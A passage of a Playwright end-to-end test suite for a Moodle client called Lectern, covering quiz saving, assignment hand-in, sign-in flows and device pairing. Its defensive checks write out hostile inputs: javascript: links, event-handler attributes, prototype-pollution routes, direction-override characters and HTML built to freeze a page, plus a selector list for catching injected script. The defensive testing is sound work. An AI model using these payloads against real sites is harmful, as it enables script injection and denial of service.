    await page.getByLabel("Answer:").blur(); // leaving the box saves again
    await page.waitForTimeout(1200);
    await page.getByText("didn't keep your answer to question 2").waitFor();
    quizServer.drop = false;
    await page.getByLabel("Your essay").fill("Two  spaces.\n    indented");
    await saved("Not everything is saved");
    await page.waitForTimeout(1200);
    assert.ok(await page.getByText("didn't keep your answer to question 2.").isVisible());
    await page.getByLabel("Your essay").fill("a < b\n\nnext");

    // Offline: leaving asks, "no" stays, and "yes" really stops the old page.
    const asked = [];
    let answer = false;
    const onDialog = (dialog) => { asked.push(dialog.message()); return answer ? dialog.accept() : dialog.dismiss(); };
    page.on("dialog", onDialog);
    quizServer.offline = true;
    await page.getByLabel("Answer:").fill("17");
    await page.getByText("Trying again shortly").waitFor();
    await page.evaluate(() => { location.hash = "#/bookmarks"; });
    await until(page, () => location.hash.startsWith("#/quiz/31/attempt/900"), "staying on the attempt");
    assert.equal(await page.getByLabel("Answer:").inputValue(), "17");
    // A failed hand-in goes back to saving.
    await page.getByRole("button", { name: "Finish and hand in" }).click();
    await page.getByRole("button", { name: "Yes, hand it in" }).click();
    await page.locator(".confirm-hand-in .form-status:not(:empty)").waitFor();
    quizServer.offline = false;
    await page.getByLabel("Answer:").fill("18");
    await page.waitForTimeout(1200);
    await saved();
    assert.equal(quizServer.saved[2].answer, "18");
    quizServer.offline = true;
    await page.getByLabel("Answer:").fill("19");
    await page.waitForTimeout(900);
    answer = true;
    await page.evaluate(() => { location.hash = "#/bookmarks"; });
    await page.getByRole("heading", { name: "Bookmarks" }).waitFor();
    quizServer.offline = false;
    assert.equal(asked.length, 2, asked.join());
    page.off("dialog", onDialog);
    await go(page, "#/quiz/31/attempt/900");

    // Answered on another device: handing in must not wipe that.
    quizServer.saved[2] = { answer: "99" };
    await page.getByRole("button", { name: "Finish and hand in" }).click();
    await page.getByRole("button", { name: "Yes, hand it in" }).click();
    await page.getByText("question 2 was changed in another tab").waitFor();
    assert.equal(changes().filter(([fn]) => fn === "mod_quiz_process_attempt").length, 0);
    assert.equal(quizServer.saved[2].answer, "99");

    // Typed just before leaving, and still there after coming back.
    await page.getByLabel("Answer:").fill("15");
    await go(page, "#/today");
    await page.waitForTimeout(300);
    assert.equal(quizServer.saved[2].answer, "15");
    await go(page, "#/quiz/31");
    await page.getByRole("link", { name: "Continue" }).click();
    await page.getByLabel("Answer:").waitFor();
    assert.equal(await page.getByLabel("Answer:").inputValue(), "15");

    await page.getByRole("button", { name: "Finish and hand in" }).click();
    await page.getByText("1 question not answered: 1.").waitFor();
    await page.getByRole("button", { name: "Keep working" }).click();
    assert.equal(changes().filter(([fn]) => fn === "mod_quiz_process_attempt").length, 0);
    await page.getByRole("button", { name: "Finish and hand in" }).click();
    await page.getByRole("button", { name: "Yes, hand it in" }).click();
    await until(page, () => location.hash.startsWith("#/quiz/31/review/900"), "the review");
    await settled(page);
    assert.equal(changes().filter(([fn]) => fn === "mod_quiz_process_attempt").length, 1);
    assert.deepEqual([quizServer.saved[2], quizServer.saved[3].answer], [{ answer: "15" }, "<p>a &lt; b</p><p>next</p>"]);
    await page.getByText("8 / 10").waitFor();
    assert.equal(await page.locator(".questions input:enabled, .questions select:enabled, .questions textarea:enabled").count(), 0);
    if (shots) await page.screenshot({ path: `${shots}/${name}-review.png`, fullPage: true });

    // A field too deep to draw makes the whole question read-only.
    quizServer.reset();
    quizServer.deep = true;
    quizServer.attempts = [{ id: 900, attempt: 1, state: "inprogress", timestart: now }];
    await go(page, "#/quiz/31/attempt/900");
    await page.getByText("can't show every part of this question").waitFor();
    assert.ok(await page.getByLabel("Near").isDisabled());
    await go(page, "#/today");

    // A question Lectern can't show: never sent, and no handing in from here.
    quizServer.reset();
    quizServer.drag = true;
    quizServer.attempts = [{ id: 900, attempt: 1, state: "inprogress", timestart: now }];
    await go(page, "#/quiz/31/attempt/900");
    await page.getByText("only works in Moodle").waitFor();
    assert.equal(await page.getByRole("button", { name: "Finish and hand in" }).count(), 0);
    await page.getByLabel("Answer:").fill("3");
    await page.waitForTimeout(1100);
    await saved();
    assert.ok(!saves().flat().some((field) => field.startsWith("q90:7_")));
    assert.equal(await page.evaluate(() => window.pwned), undefined);
    assert.ok(!(await stored(page)).includes("open sesame"), "quiz passwords are never stored");
  }

  async function handInWork(page) {
    const config = (plugin, key, value) => ({ subtype: "assignsubmission", plugin, name: key, value });
    const list = answers.mod_assign_get_assignments;
    const status = answers.mod_assign_get_submission_status;
    const work = { status: "new", files: [], text: "", time: 1 };
    const folder = [];
    let next = 70;
    answers.mod_assign_get_assignments = () => { const l = list(); Object.assign(l.courses[0].assignments[0], { submissiondrafts: 1, requiresubmissionstatement: 1, submissionstatement: "<p>My own work</p>",
      configs: [config("file", "enabled", "1"), config("onlinetext", "enabled", "1"), config("file", "maxfilesubmissions", "3"), config("file", "filetypeslist", ".txt")] }); return l; };
    answers.mod_assign_get_submission_status = () => ({ lastattempt: { canedit: work.status !== "submitted", cansubmit: work.status === "draft", locked: false, graded: false, submission: { status: work.status, timemodified: work.time, plugins: [
      { type: "file", fileareas: [{ area: "submission_files", files: work.files.map((f) => ({ filename: f, filepath: "/", fileurl: `${BASE}/webservice/pluginfile.php/9/${f}`, filesize: 0 })) }] },
      { type: "onlinetext", editorfields: [{ name: "onlinetext", text: work.text, format: 1 }] }] } }, warnings: [] });
    answers.upload = (file) => { folder.push(file); return [{ itemid: next, filename: file }]; };
    answers.mod_assign_save_submission = (b) => {
      if (b.get("plugindata[files_filemanager]")) { assert.equal(b.get("plugindata[files_filemanager]"), String(next++)); work.files = folder.splice(0); }
      Object.assign(work, { status: "draft", text: b.get("plugindata[onlinetext_editor][text]"), time: work.time + 1 });
      return [];
    };
    answers.mod_assign_submit_for_grading = (b) => { assert.equal(b.get("acceptsubmissionstatement"), "1"); work.status = "submitted"; return []; };
    await go(page, "#/assignment/21");
    await page.getByLabel("Your answer").fill("Hello <there>");
    await page.getByLabel("Add files").setInputFiles({ name: "bad.exe", mimeType: "text/plain", buffer: Buffer.from("x") });
    await page.getByText("isn't a type this assignment takes").waitFor();
    await page.getByRole("button", { name: "Remove bad.exe" }).click();
    await page.getByLabel("Add files").setInputFiles([{ name: "one.txt", mimeType: "text/plain", buffer: Buffer.from("1") }, { name: "two.txt", mimeType: "text/plain", buffer: Buffer.from("2") }]);
    if (shots) await page.screenshot({ path: `${shots}/${name}-handin.png`, fullPage: true });
    await page.getByRole("button", { name: "Save draft" }).click();
    await page.getByRole("button", { name: "Hand in for marking" }).waitFor();
    assert.deepEqual([work.files, work.text], [["one.txt", "two.txt"], "<p>Hello &lt;there&gt;</p>"]);
    await page.getByRole("button", { name: "Remove one.txt" }).click();
    await page.getByLabel("Add files").setInputFiles({ name: "three.txt", mimeType: "text/plain", buffer: Buffer.from("3") });
    await page.getByRole("button", { name: "Save draft" }).click();
    for (let i = 0; i < 60 && !work.files.includes("three.txt"); i++) await page.waitForTimeout(50);
    assert.deepEqual(work.files, ["two.txt", "three.txt"], "files that stay are sent again");
    await settled(page);
    await page.waitForTimeout(300);
    await page.getByRole("button", { name: "Hand in for marking" }).click();
    await page.getByRole("button", { name: "Yes, hand it in" }).click();
    await page.getByText("Agree to the statement first").waitFor();
    assert.equal(work.status, "draft");
    await page.getByLabel("My own work").check();
    await page.getByRole("button", { name: "Yes, hand it in" }).click();
    await page.locator(".chip", { hasText: /^Handed in$/ }).waitFor();
    assert.equal(await page.getByRole("button", { name: "Save draft" }).count(), 0);
    answers.mod_assign_get_assignments = list;
    answers.mod_assign_get_submission_status = status;
  }

  // Bookmarks, search, previews, activities and a second Moodle.
  async function reading(page) {
    const toggleAll = (open) => page.evaluate((o) => document.querySelectorAll("details.section").forEach((d) => { d.open = o; }), open);
    await go(page, "#/course/101");
    await toggleAll(false);
    await page.waitForTimeout(100);
    await page.locator("details.section summary").first().click();
    await page.waitForTimeout(100);
    await go(page, "#/courses");
    await go(page, "#/course/101");
    assert.deepEqual(await page.evaluate(() => [...document.querySelectorAll("details.section")].map((d) => d.open)), [true, false], "open sections are remembered");
    await page.getByText("1 of 2 activities complete").waitFor();
    const slot = page.locator(".module", { hasText: "Pick a slot" });
    await slot.getByRole("button", { name: /^Open activity/ }).click();
    await slot.getByText("Your vote").waitFor();

    // A PDF shows in the page whatever type Moodle claims; anything else is refused.
    if (await page.evaluate(() => navigator.pdfViewerEnabled)) {
      await page.getByRole("button", { name: "Preview: slides.pdf" }).click();
      await page.locator("iframe.pdf").waitFor();
      assert.ok((await page.locator("iframe.pdf").getAttribute("src")).startsWith("blob:"));
      await page.waitForTimeout(500);
      if (shots) await page.screenshot({ path: `${shots}/${name}-pdf.png`, fullPage: true });
      await page.getByRole("button", { name: "Hide: slides.pdf" }).click();
      await page.getByRole("button", { name: "Preview: fake.pdf" }).click();
      await page.getByText("isn't a readable PDF").waitFor();
      assert.equal(await page.locator("iframe").count(), 0);
      assert.equal(await page.evaluate(() => window.pwned), undefined);
    } else console.log(`${name}: no PDF viewer here, preview not checked`);

    await go(page, "#/course/101?item=16");
    assert.match(await page.evaluate(() => document.activeElement.textContent), /Slides/, "a search result opens at its item");

    await go(page, "#/courses");
    await page.getByRole("link", { name: "Physics 101 & Lab" }).click({ button: "right" });
    await page.getByRole("menuitem", { name: "Bookmark" }).click();
    await page.getByText("More", { exact: true }).click();
    await page.getByRole("link", { name: "Bookmarks (1)" }).click();
    await page.getByRole("heading", { name: "Courses (1)" }).waitFor();
    await page.locator("#main").getByRole("link", { name: "Physics 101 & Lab" }).click();
    await until(page, () => location.hash.startsWith("#/course/101"), "the bookmarked course");
    await settled(page);

    await go(page, "#/search");
    await page.getByRole("searchbox").fill("lab <b>");
    await page.getByRole("searchbox").press("Enter");
    await page.getByText("No matches for").waitFor();
    await page.getByRole("searchbox").fill("lab rep");
    await page.getByRole("searchbox").press("Enter");
    await page.getByRole("link", { name: "Lab report" }).first().click();
    await page.getByRole("heading", { name: "Instructions" }).waitFor();

    await go(page, "#/grades");
    assert.ok(await page.getByRole("rowheader", { name: "Test 2" }).count() > 0);
    await page.getByLabel("Only show items with a mark").check();
    assert.equal(await page.getByRole("rowheader", { name: "Test 2" }).count(), 0);

    await go(page, "#/add");
    await address(page, OTHER);
    await page.getByLabel("Username").fill("sam");
    await page.getByLabel("Password").fill("right");
    await page.getByRole("button", { name: "Sign in", exact: true }).click();
    const picker = page.getByLabel("Moodle to show");
    await picker.waitFor();
    await settled(page);
    await go(page, "#/courses");
    await page.getByRole("link", { name: "Painting" }).waitFor();
    if (shots) await page.screenshot({ path: `${shots}/${name}-two.png` });
    const size = page.viewportSize();
    for (const width of [320, 360, 390]) {
      await page.setViewportSize({ width, height: 850 });
      const rows = await page.evaluate(() => ({
        // One row for these three, and every tab in full below it.
        tops: [".brand", ".site-picker", ".account-link"].map((s) => { const r = document.querySelector(s).getBoundingClientRect(); return (r.top + r.bottom) / 2; }),
        cut: document.querySelector(".nav").scrollWidth - document.querySelector(".nav").clientWidth,
        tall: document.querySelector(".header-row").offsetHeight,
      }));
      assert.ok(Math.max(...rows.tops) - Math.min(...rows.tops) < 3 && rows.cut <= 0 && rows.tall < 120, `phone header at ${width}px: ${JSON.stringify(rows)}`);
      if (shots) await page.screenshot({ path: `${shots}/${name}-two-${width}.png` });
    }
    await page.getByText("More", { exact: true }).click();
    await page.locator(".more-links").getByRole("link", { name: "Grades" }).waitFor();
    if (shots) await page.screenshot({ path: `${shots}/${name}-more.png` });
    await page.getByText("More", { exact: true }).click();
    await page.setViewportSize(size);
    await go(page, "#/bookmarks");
    await page.getByText("Nothing here yet").waitFor();
    await go(page, "#/account");
    await page.getByRole("link", { name: "Show Example College" }).click();
    await until(page, () => location.hash === "#/today?m=moodle.example.edu", "the other Moodle");
    await settled(page);
    await picker.selectOption({ label: "Other College" });
    await until(page, () => location.hash.includes("learn.example.org"), "the second Moodle");
    await settled(page);
    await go(page, "#/course/101");
    await picker.selectOption({ label: "Example College" });
    await page.getByRole("link", { name: "Physics 101 & Lab" }).first().waitFor();
    assert.match(page.url(), /#\/courses\?m=moodle\.example\.edu$/, "a course number never carries over");
    await go(page, "#/course/101?m=evil.example");
    await page.getByText("aren't signed in to here").waitFor();
    await go(page, "#/account");
    await page.getByRole("button", { name: "Sign out of Other College" }).click();
    await page.getByText("You're signed out").waitFor();
    await settled(page);
    assert.ok(!(await stored(page)).includes("learn.example.org"));
    assert.equal(await picker.count(), 0);
  }

  const { context, page } = await open();
  await page.goto(site + "/?site=https://evil.example#/today?site=https://evil.example");
  assert.equal(await page.getByLabel("Moodle site address").inputValue(), "", "address must never be prefilled from a link");
  if (shots) mkdirSync(shots, { recursive: true });
  for (const [width, colorScheme] of [[360, "dark"], [360, "light"], [820, "light"], [1200, "dark"], [1200, "light"]]) {
    await page.setViewportSize({ width, height: 850 });
    await page.emulateMedia({ colorScheme });
    assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), `sign-in overflows at ${width}px`);
    assert.ok(await page.evaluate(() => [...document.images].every((i) => i.complete && i.naturalWidth)), "sign-in pictures load");
    if (shots) await page.screenshot({ path: `${shots}/${name}-signin-${width}-${colorScheme}.png`, fullPage: true });
  }
  // The privacy page opens beside the site, and needs nothing but its own files.
  const [privacy] = await Promise.all([context.waitForEvent("page"), page.getByRole("link", { name: "Privacy" }).click()]);
  await privacy.getByRole("heading", { name: "Privacy", exact: true }).waitFor();
  for (const [width, colorScheme] of [[1200, "light"], [360, "light"], [360, "dark"]]) {
    await privacy.setViewportSize({ width, height: 850 });
    await privacy.emulateMedia({ colorScheme });
    assert.ok(await privacy.evaluate(() => document.documentElement.scrollWidth <= innerWidth), `privacy overflows at ${width}px`);
    if (shots) await privacy.screenshot({ path: `${shots}/${name}-privacy-${width}-${colorScheme}.png`, fullPage: true });
  }
  await privacy.getByRole("link", { name: "Back to Lectern" }).click();
  await privacy.getByLabel("Moodle site address").waitFor();
  await privacy.close();
  await page.getByRole("button", { name: "Need a hand?" }).click();
  await page.getByRole("dialog").getByText("right place").waitFor();
  if (shots) await page.screenshot({ path: `${shots}/${name}-help.png` });
  await page.getByRole("button", { name: "Got it, thank you" }).click();
  await page.getByRole("dialog").waitFor({ state: "hidden" });
  await address(page, "http://moodle.example.edu");
  await page.getByText("only connects over HTTPS").waitFor();
  await address(page, BASE + "/course/view.php?id=4");
  await page.getByLabel("Username").fill("sam");
  await page.getByLabel("Password").fill("wrong");
  await page.getByRole("button", { name: "Sign in", exact: true }).click();
  await page.getByText("didn't accept that username").waitFor();
  assert.equal(await page.getByLabel("Password").inputValue(), "");
  await page.getByLabel("Password").fill("right");
  await page.getByRole("button", { name: "Sign in", exact: true }).click();
  await page.locator(".nav").waitFor();
  await settled(page);
  if (part === "changes") {
    await fillingIn(page);
    await acting(page);
    await handInWork(page);
    await takeQuiz(page);
    return finish();
  }
  const saved = await stored(page);
  assert.ok(saved.includes(TOKEN) && !saved.includes("neverstored") && !saved.includes("right"));

  const routes = ["today", "courses", "course/101", "course/102", "assignments", "grades", "calendar", "announcements", "announcements?course=101", "notifications", "account", "assignment/21", "forums/101", "forum/701", "discussion/801", "search?q=lab", "bookmarks", "calendar?show=assignments", "messages", "messages/44", "settings", "quizzes", "quiz/31"];
  const sweep = async (page, sizes) => { for (const [width, colorScheme] of sizes) {
    await page.setViewportSize({ width, height: 850 });
    // The student's choice counts, not the device's.
    await page.emulateMedia({ colorScheme: colorScheme === "dark" ? "light" : "dark" });
    if (colorScheme === "dark") {
      await page.evaluate(() => localStorage.setItem("lectern:colours:v1", "dark"));
      await page.reload();
      await settled(page);
    }
    assert.equal(await page.evaluate(() => getComputedStyle(document.documentElement).colorScheme), colorScheme);
    for (const route of routes) {
      await go(page, "#/" + route);
      await page.evaluate(() => document.querySelectorAll("#main details").forEach((d) => { d.open = true; }));
      await page.waitForTimeout(60);
      if (route === "course/101") {
        const closed = page.getByRole("button", { name: /^Open activity/ });
        while (await closed.count()) await closed.first().click();
        await until(page, () => !document.querySelector("#main [aria-busy]"), "the activities");
      }
      const report = await page.evaluate(() => ({
        wide: document.documentElement.scrollWidth - innerWidth,
        h1: document.querySelectorAll("h1").length,
        error: document.querySelector("#main .error")?.textContent,
        bad: document.querySelectorAll("#main script, #main iframe, #main object, #main embed, #main style, #main svg, #main link, #main meta, #main base, .moodle-html form, .moodle-html input, .moodle-html button, .moodle-html [style], .moodle-html [class], .moodle-html [id], a[href^='javascript'], a[href^='data']").length,
        token: document.documentElement.outerHTML.includes(JSON.parse(localStorage.getItem("lectern:site:v1"))[0].token),
        blankLinks: [...document.querySelectorAll("a[href^=http]")].filter((a) => !/noopener/.test(a.rel)).length,
        pwned: window.pwned,
        // Links inside a sentence or Moodle's own content are exempt, and
        // a .cover link stretches over its whole card.
        small: [...document.querySelectorAll("a[href], button, select, summary, input:not([type=radio], [type=checkbox])")]
          .filter((e) => !e.closest(".moodle-html, .question-body, .skip-link") && e.checkVisibility() && (getComputedStyle(e).display !== "inline" || /^H[2-4]$/.test(e.parentElement.tagName)) && !e.matches(".cover"))
          .map((e) => [e, e.getBoundingClientRect()]).filter(([, r]) => r.width > 1 && (r.height < 43.5 || r.width < 43.5))
          .map(([e, r]) => `${e.tagName} "${e.textContent.trim().slice(0, 30)}" ${Math.round(r.width)}x${Math.round(r.height)}`),
      }));
      if (width < 700) assert.deepEqual(report.small, [], `${route}: too small to tap`);
      assert.ok(report.wide <= 0, `${route} overflows by ${report.wide}px at ${width}px`);
      assert.deepEqual([report.h1, report.error, report.bad, report.token, report.blankLinks, report.pwned], [1, undefined, 0, false, 0, undefined], `${route} ${JSON.stringify(report)}`);
      if (shots) await page.screenshot({ path: `${shots}/${name}-${route.replace(/[/?=]/g, "-")}-${width}-${colorScheme}.png`, fullPage: true });
    }
  } };
  await Promise.all([[1200, "light"], [360, "light"], [1200, "dark"], [360, "dark"]].map(async (size, i) => {
    if (i === 0) return sweep(page, [size]);
    // The narrow ones act like a phone with a touch screen.
    const phone = size[0] < 700 && { hasTouch: true, ...(name !== "firefox" && { isMobile: true }) };
    const beside = await open({ storageState: await context.storageState(), ...phone });
    await beside.page.goto(site);
    await sweep(beside.page, [size]);
    await beside.context.close();
  }));
  await page.setViewportSize({ width: 1200, height: 850 });

  await go(page, "#/course/101");
  await page.evaluate(() => document.querySelectorAll("details").forEach((d) => { d.open = true; }));
  await until(page, () => [...document.querySelectorAll(".moodle-html img")].some((i) => i.src.startsWith("blob:") && i.naturalWidth === 1), "the course image");
  assert.ok(!(await page.locator("#main").textContent()).includes("\u202E"), "direction tricks are never shown");
  await page.evaluate(() => {
    const original = URL.createObjectURL.bind(URL);
    URL.createObjectURL = (blob) => { window.savedType = blob.type; return original(blob); };
  });
  const [download] = await Promise.all([page.waitForEvent("download"), page.getByRole("button", { name: /download/i }).first().click()]);
  assert.equal(await page.evaluate(() => window.savedType), "application/octet-stream", "files are never given a type a browser would run");
  assert.ok(!download.suggestedFilename().includes("\u202E"), "direction tricks are removed from file names");
  await page.getByRole("button", { name: /download/i }).nth(1).click();
  await page.getByText("isn't stored on your Moodle").waitFor();
  for (const hash of ["#/course/abc", "#/course/-1", "#/__proto__", "#/constructor", "#/calendar?month=<img>"]) await go(page, hash);

  await reading(page);
  assert.deepEqual(changes(), [], "opening and reading pages never changes anything");

  // Content built to freeze the page, or to keep it busy after leaving.
  const normal = answers.core_course_get_contents;
  const span = '<table>' + ('<tr>' + '<td colspan="100" rowspan="100">x</td>'.repeat(50) + "</tr>").repeat(20) + "</table>";
  const flood = Array.from({ length: 5000 }, (_, i) => `<img src="${BASE}/pluginfile.php/9/slow/${i}.png">`).join("");
  let hostile = 200;
  for (const summary of [span, "<b>".repeat(60000), flood]) {
    const before = Date.now();
    const id = ++hostile;
    answers.core_course_get_contents = () => [{ id: 1, name: "Week 1", summary, uservisible: true, modules: [] }];
    await go(page, `#/course/${id}?section=1`);
    await go(page, "#/calendar?month=2026-01");
    assert.ok(Date.now() - before < 4000, `hostile page took ${Date.now() - before}ms`);
  }
  answers.core_course_get_contents = normal;
  await page.waitForTimeout(1500); // long enough for a leftover queue to show itself
  const slow = requests.filter((r) => r.url.includes("/slow/")).length;
  assert.ok(slow > 0 && slow <= 10, "images stop loading once the page is left");

  // Leaving a slow page: its answer must not replace the page being read.
  answers.core_course_get_contents = async () => { await new Promise((r) => setTimeout(r, 700)); return []; };
  await page.evaluate(() => { location.hash = "#/course/300"; });
  await page.waitForTimeout(100);
  await go(page, "#/account");
  await page.waitForTimeout(900);
  assert.equal(await page.locator("h1").textContent(), "Account");
  answers.core_course_get_contents = normal;

  // h() refuses script addresses and markup attributes however they're spelt.
  // The packed site has no such file, so the test supplies the source.
  await context.route(site + "/js/core/dom.js", (route) => route.fulfill({ contentType: "text/javascript", path: fileURLToPath(new URL("../../site/js/core/dom.js", import.meta.url)) }));
  const refused = await page.evaluate(async () => {
    const { h } = await import("/js/core/dom.js");
    const throws = (props) => { try { h("a", props); return false; } catch { return true; } };
    return [h("a", { HREF: "javascript:1" }).hasAttribute("href"), h("a", { href: "java\nscript:1" }).hasAttribute("href"),
      throws({ onclick: "x()" }), throws({ style: "x" }), throws({ srcdoc: "x" })];
  });
  assert.deepEqual(refused, [false, false, true, true, true]);

  // Trusted Types and the CSP are the second line of defence.
  if (name === "chromium") {
    const blocked = await page.evaluate(() => { try { document.createElement("div").innerHTML = "<b>x</b>"; return false; } catch { return true; } });
    assert.ok(blocked, "Trusted Types must block innerHTML");
    problems.splice(0, problems.length, ...problems.filter((p) => !/TrustedHTML|Trusted Type/i.test(p)));
  }

  // A second tab signing out signs this one out too.
  const other = await context.newPage();
  await other.goto(site + "/#/account");
  await other.getByRole("button", { name: "Sign out" }).click();
  await other.getByText("You're signed out").waitFor();
  await page.getByLabel("Moodle site address").waitFor();
  assert.equal(await stored(page), "[{},{}]", "sign-out leaves nothing behind");
  await context.close();

  // A slow sign-in finishing late must not replace the person who signed in next.
  const race = await open();
  await race.page.goto(site);
  await signIn(race.page, "slow");
  await race.page.getByRole("button", { name: "Change" }).click();
  await signIn(race.page, "sam");
  await race.page.locator(".nav").waitFor();
  const kept = await stored(race.page);
  await race.page.waitForTimeout(2000);
  assert.equal(await stored(race.page), kept);
  await go(race.page, "#/account");
  await race.page.getByRole("button", { name: "Sign out" }).click();
  // The late answer above arrives with nobody signed in: still ignored.
  await signIn(race.page, "slow");
  await race.page.getByRole("button", { name: "Change" }).click();
  await race.page.waitForTimeout(2000);
  assert.equal(await stored(race.page), "[{},{}]");

  // Signing out also reaches a tab with its own session-only copy.
  await address(race.page, BASE);
  await race.page.getByLabel("Username").fill("sam");
  await race.page.getByLabel("Password").fill("right");
  await race.page.getByRole("checkbox").uncheck();
  await race.page.getByRole("button", { name: "Sign in", exact: true }).click();
  await race.page.locator(".nav").waitFor();
  const copy = await race.page.evaluate(() => sessionStorage.getItem("lectern:site:v1"));
  const twin = await race.context.newPage();
  await twin.goto(site);
  await twin.evaluate((value) => sessionStorage.setItem("lectern:site:v1", value), copy);
  await twin.reload();
  await twin.locator(".nav").waitFor();
  await go(race.page, "#/account");
  await race.page.getByRole("button", { name: "Sign out" }).click();
  await twin.getByLabel("Moodle site address").waitFor();
  assert.equal(await stored(twin), "[{},{}]");
  await race.context.close();

  // Older Moodle: lookup blocked, student picks the university's own page.
  state.config = false;
  const second = await open();
  await second.page.goto(site);
  await address(second.page, "moodle.example.edu");
  await second.page.getByRole("button", { name: /its own page/ }).click();
  const [popup] = await Promise.all([second.context.waitForEvent("page"), second.page.getByRole("link", { name: "Open the sign-in page" }).click()]);
  await popup.waitForLoadState();
  assert.equal(await popup.evaluate(() => window.opener), null);
  const passport = state.launch.searchParams.get("passport");
  const link = (pass, scheme = "lectern") => scheme + "://token=" + Buffer.from([createHash("md5").update(BASE + pass).digest("hex"), TOKEN].join(":::")).toString("base64");
  const box = second.page.getByLabel("Link from Moodle");
  await box.fill(link("someone-elses"));
  await second.page.getByRole("button", { name: "Connect", exact: true }).click();
  await second.page.getByText("different sign-in").waitFor();
  await second.page.getByRole("checkbox").uncheck();
  await box.fill(link(passport));
  await second.page.getByRole("button", { name: "Connect", exact: true }).click();
  await second.page.locator(".nav").waitFor();
  await settled(second.page);
  assert.equal(await second.page.evaluate(() => localStorage.length), 0, "unticked: nothing kept after the tab closes");

  await connectAutomatically(link);
  await useAnotherDevice();

  // An expired token returns to sign-in and is removed.
  state.expired = true;
  await second.page.reload();
  await second.page.getByText("sign-in has expired").waitFor();
  assert.ok(!(await stored(second.page)).includes(TOKEN));

  // The browser opens the handler's address itself, so this does the same.
  async function connectAutomatically(link) {
    const { page, context } = await open();
    await page.goto(site);
    const button = page.getByRole("button", { name: /^Connect automatically/ });
    if (shots) await page.screenshot({ path: `${shots}/${name}-options.png`, fullPage: true });
    if (name === "webkit") {
      assert.ok(await button.isDisabled(), "Safari can't, so it can't be chosen");
      await page.getByText("Not in this browser").waitFor();
      return context.close();
    }
    await button.click();
    await page.getByText("Enter your Moodle address").waitFor();
    await page.getByLabel("Moodle site address").fill(BASE);
    await button.click();
    await page.getByRole("heading", { name: "Connect automatically" }).waitFor();
    // Chromium ignores a request for a handler it already lists, even one it
    // doesn't use, so the old entry has to go first or it never asks again.
    await page.evaluate(() => {
      globalThis.asked = [];
      for (const name of ["unregisterProtocolHandler", "registerProtocolHandler"]) {
        if (navigator[name]) navigator[name] = (...args) => { asked.push([name, ...args]); };
      }
    });
    await page.getByRole("button", { name: "Let Lectern open" }).click();
    await page.getByText("If your browser asked").waitFor();
    const handler = ["web+lectern", `${site}/connect/#%s`];
    assert.deepEqual(await page.evaluate(() => asked), [
      ...(name === "chromium" ? [["unregisterProtocolHandler", ...handler]] : []),
      ["registerProtocolHandler", ...handler],
    ]);
    if (shots) await page.screenshot({ path: `${shots}/${name}-automatic.png`, fullPage: true });
    const [university] = await Promise.all([context.waitForEvent("page"), page.getByRole("link", { name: "Open the sign-in page" }).click()]);
    await university.waitForLoadState();
    assert.equal(state.launch.searchParams.get("urlscheme"), "web+lectern");
    const before = university.url();
    const arrive = (pass) => university.evaluate((to) => { location.href = to; }, `${site}/connect/#${encodeURIComponent(link(pass, "web+lectern"))}`).catch(() => {});
    await arrive("someone-elses");
    await page.getByText("different sign-in").waitFor();
    assert.equal(await page.locator(".nav").count(), 0);
    // The tab reloads while the student is signing in, and remembers the choice.
    await page.getByRole("checkbox").uncheck();
    await page.reload();
    await page.getByRole("heading", { name: "Connect automatically" }).waitFor();
    assert.ok(!(await page.getByRole("checkbox").isChecked()));
    await arrive(state.launch.searchParams.get("passport"));
    await page.getByText("You can close Moodle's window").waitFor();
    await page.locator(".nav").waitFor();
    assert.ok(!(await page.evaluate(() => JSON.stringify(localStorage))).includes(TOKEN));
    await settled(page);
    assert.ok(await page.getByText("You can close Moodle's window").isVisible(), "still there once the page has loaded");
    assert.equal(university.url(), before, "the link never becomes a page, so it isn't in the history");
    await context.close();
  }

  async function useAnotherDevice() {
    const computer = await open();
    await computer.page.goto(site);
    await signIn(computer.page, "sam");
    await computer.page.locator(".nav").waitFor();
    await go(computer.page, "#/settings");
    await computer.page.getByRole("button", { name: "Show the QR code" }).click();
    await computer.page.locator(".qr-code").waitFor();
    if (shots) await computer.page.locator(".card", { has: computer.page.locator(".qr-code") }).screenshot({ path: `${shots}/${name}-qr.png` });
    const { pixels, size } = await computer.page.evaluate(() => {
      const canvas = document.querySelector(".qr-code");
      return { pixels: Array.from(canvas.getContext("2d").getImageData(0, 0, canvas.width, canvas.height).data), size: canvas.width };
    });
    const scanned = jsQR(Uint8ClampedArray.from(pixels), size, size).data;
    assert.ok(scanned.startsWith(site + "/#phone=") && !scanned.includes(TOKEN));
    assert.equal(await computer.page.locator("p.phone-code").count(), 0, "never both at once");
    await computer.page.getByRole("button", { name: "I've scanned it" }).click();
    const code = await computer.page.locator("p.phone-code").textContent();
    assert.equal(await computer.page.locator(".qr-code").count(), 0, "never both at once");
    if (shots) await computer.page.locator(".card", { has: computer.page.locator("p.phone-code") }).screenshot({ path: `${shots}/${name}-qr-code.png` });
    await computer.page.getByRole("button", { name: "Done" }).click();
    assert.equal(await computer.page.locator("p.phone-code").count(), 0);

    const phone = await open({ viewport: { width: 390, height: 844 } });
    await phone.page.goto(scanned);
    const box = phone.page.getByLabel("Code from your other screen");
    await box.waitFor();
    assert.equal(phone.page.url(), site + "/");
    assert.equal(await phone.page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), true);
    if (shots) await phone.page.screenshot({ path: `${shots}/${name}-phone.png`, fullPage: true });
    await box.fill("2222-2222");
    await phone.page.getByRole("button", { name: "Sign in", exact: true }).click();
    await phone.page.getByText("doesn't match").waitFor();
    assert.equal(await stored(phone.page), "[{},{}]");
    await box.fill(code.toLowerCase());
    await phone.page.getByRole("button", { name: "Sign in", exact: true }).click();
    await phone.page.locator(".nav").waitFor();
    await settled(phone.page);
    // Scanning again while signed in asks for the code, and can be cancelled.
    await phone.page.evaluate((to) => { location.hash = to; }, new URL(scanned).hash);
    await box.waitFor();
    await phone.page.getByRole("link", { name: "Cancel" }).click();
    await phone.page.locator(".nav").waitFor();
    await computer.context.close();
    await phone.context.close();
  }

  await finish();
  async function finish() {
  for (const request of requests) {
    assert.ok(!request.headers.referer && !request.headers.cookie, "no referrer or cookies to " + request.url);
    if (request.body.has("password")) assert.ok([BASE, OTHER].some((base) => request.url === base + "/login/token.php"));
  }
  // Older full Chromium builds log what they refused while parsing Moodle's
  // HTML into its inert document. Nothing ran: window.pwned is checked above.
  const refused = /^console: (Applying inline style|Executing inline event handler) violates/;
  assert.deepEqual([...new Set(problems)].filter((p) => !(process.env.CHROMIUM && refused.test(p))), []);
  await browser.close();
  server.close();
